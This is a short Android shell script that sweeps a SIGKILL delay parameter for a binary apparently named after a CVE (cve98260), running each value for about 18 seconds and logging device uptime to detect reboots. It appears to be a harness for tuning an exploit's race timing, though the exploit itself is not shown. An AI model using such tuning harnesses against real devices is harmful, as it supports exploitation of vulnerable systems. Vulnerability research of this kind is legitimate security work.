#!/system/bin/sh
# Sweep the SIGKILL delay; each value runs ~18s (~3800 rounds).
for u in 20 50 80 120 160 240 320 500 800 1500; do
  echo "=== u=$u  uptime=$(cut -d' ' -f1 /proc/uptime)"
  timeout 22 /data/local/tmp/cve98260 -d 18 -u $u 2>&1 | tail -2
  echo "    after: uptime=$(cut -d' ' -f1 /proc/uptime)"
done
echo "=== sweep finished"
